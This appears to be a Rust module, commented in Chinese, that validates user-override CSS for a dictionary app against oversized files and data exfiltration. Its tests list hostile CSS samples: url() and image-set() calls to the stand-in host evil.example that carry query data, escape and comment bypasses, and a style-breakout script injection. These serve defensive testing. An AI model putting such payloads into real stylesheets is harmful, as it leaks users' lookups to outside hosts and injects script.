//! 词典的用户覆盖样式:写入前的校验。
//!
//! 每本词典的样式分两层:默认层(本地词典是 MDX 自带的样式,在线词典是内置样式)
//! 和用户覆盖层(一个独立的样式文件,在默认层之后加载)。覆盖层可以由 MCP 的代理写入,
//! 所以要防两件事:文件过大;通过样式把查词内容发到外部
//! (例如 `background: url(https://外部/?q=…)`)。

/// 一份覆盖样式的最大字节数。
pub const MAX_BYTES: usize = 64 * 1024;

/// 校验一份覆盖样式。通过时返回去掉首尾空白的内容。
///
/// 规则:
/// - 不超过 [`MAX_BYTES`];
/// - 不允许 `@import`;
/// - `url(...)` 只能指向本词典的资源(相对路径)或 `data:` 内嵌数据,
///   不能是 `http:`、`https:`、`//` 开头的外部地址,也不能是其他协议;
/// - 不允许 `</style`、`<script`(样式文件里用不到,出现就是想跳出样式);
/// - 不允许 `expression(`、`javascript:` 这类旧式的脚本入口。
pub fn validate(css: &str) -> Result<String, String> {
    if css.len() > MAX_BYTES {
        return Err(format!("样式太大:{} 字节,上限 {MAX_BYTES} 字节", css.len()));
    }
    // 去掉注释和反斜杠转义后再检查,免得用 `u\72l(` 或 `/**/` 绕过
    let plain = strip_comments(css);
    if plain.contains('\\') {
        return Err("样式里不能使用反斜杠转义".into());
    }
    let lower = plain.to_lowercase();
    for (needle, why) in [
        ("@import", "不能用 @import 引入其他样式"),
        ("</style", "不能包含 </style"),
        ("<script", "不能包含 <script"),
        ("expression(", "不能使用 expression()"),
        ("javascript:", "不能使用 javascript: 地址"),
    ] {
        if lower.contains(needle) {
            return Err(why.to_string());
        }
    }
    let mut rest = lower.as_str();
    while let Some(i) = rest.find("url(") {
        let after = &rest[i + 4..];
        let end = after.find(')').ok_or("url( 没有配对的右括号")?;
        let target = after[..end].trim().trim_matches(['"', '\'']).trim();
        let external = target.starts_with("//")
            || target.split_once(':').is_some_and(|(scheme, _)| {
                scheme != "data" && scheme.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '+' | '-' | '.'))
            });
        if external {
            return Err(format!("url() 不能指向外部地址:{target}"));
        }
        rest = &after[end..];
    }
    // image-set()、src() 等也能直接用字符串写地址(不经过 url())。逐个取出引号字符串:
    // 以 `//` 开头(协议相对地址)或带外部协议的,都当作外部地址
    for s in quoted_strings(&lower) {
        let s = s.trim();
        if s.starts_with("//")
            || ["http:", "https:", "ftp:", "ws:", "wss:", "file:"].iter().any(|p| s.starts_with(p))
        {
            return Err(format!("样式里的字符串不能是外部地址:{s}"));
        }
    }
    // 带协议的地址在任何位置都再拦一次
    for scheme in ["http://", "https://", "ftp://", "ws://", "wss://"] {
        if lower.contains(scheme) {
            return Err(format!("样式里不能出现外部地址({scheme}…)"));
        }
    }
    Ok(css.trim().to_string())
}

/// 取出所有单引号、双引号字符串的内容(已去掉反斜杠的情况下,不需要处理转义)。
fn quoted_strings(css: &str) -> Vec<&str> {
    let mut out = Vec::new();
    let mut rest = css;
    while let Some(i) = rest.find(['"', '\'']) {
        let quote = rest.as_bytes()[i] as char;
        let after = &rest[i + 1..];
        match after.find(quote) {
            Some(j) => {
                out.push(&after[..j]);
                rest = &after[j + 1..];
            }
            None => {
                out.push(after);
                break;
            }
        }
    }
    out
}

fn strip_comments(css: &str) -> String {
    let mut out = String::with_capacity(css.len());
    let mut rest = css;
    while let Some(i) = rest.find("/*") {
        out.push_str(&rest[..i]);
        match rest[i + 2..].find("*/") {
            Some(j) => rest = &rest[i + 2 + j + 2..],
            None => return out,
        }
    }
    out.push_str(rest);
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn accepts_ordinary_css() {
        let css = "  .def { color: #333; font-size: 15px; }\n/* 注释 */\n.pos::before { content: '▸'; }  ";
        assert_eq!(validate(css).unwrap(), css.trim());
        assert!(validate(".a { background: url(img/bg.png); }").is_ok());
        assert!(validate(".a { background: url('data:image/png;base64,AAAA'); }").is_ok());
        assert!(validate("").is_ok());
    }

    #[test]
    fn rejects_external_and_escapes() {
        for bad in [
            ".a { background: url(https://evil.example/x?q=1); }",
            ".a { background: URL( 'http://evil.example/x' ); }",
            ".a { background: url(//evil.example/x); }",
            "@import 'other.css';",
            "@IMPORT url(x.css);",
            ".a { background: u\\72l(https://evil.example); }",
            ".a { background: url(/**/https://evil.example); }",
            ".a { background: image-set('https://evil.example/a.png' 1x); }",
            "</style><script>alert(1)</script>",
            ".a { width: expression(alert(1)); }",
            ".a { background: url(javascript:alert(1)); }",
            ".a { background: url(file:///c:/x); }",
            ".a { background: url(x.png; }",
        ] {
            assert!(validate(bad).is_err(), "应拒绝:{bad}");
        }
        assert!(validate(&"a".repeat(MAX_BYTES + 1)).unwrap_err().contains("太大"));
    }

    #[test]
    fn rejects_protocol_relative_strings() {
        for bad in [
            ".a { background: image-set(\"//evil.example/a.png\" 1x); }",
            ".a { background: -webkit-image-set('//evil.example/a.png' 1x); }",
            ".a { background: image-set(\" //evil.example/a.png\" 1x); }",
            ".a::after { content: \"//evil.example\"; }",
        ] {
            assert!(validate(bad).unwrap_err().contains("字符串"), "应拒绝:{bad}");
        }
        for good in [
            ".a::after { content: \"Note: see below\"; }",
            ".a { background: url(img/a.png); }",
            ".a { background: url('data:image/png;base64,//8A'); }",
            ".a { filter: url(#shadow); }",
            "/* http://example.com */ .a{}",
        ] {
            assert!(validate(good).is_ok(), "应通过:{good}");
        }
    }
}
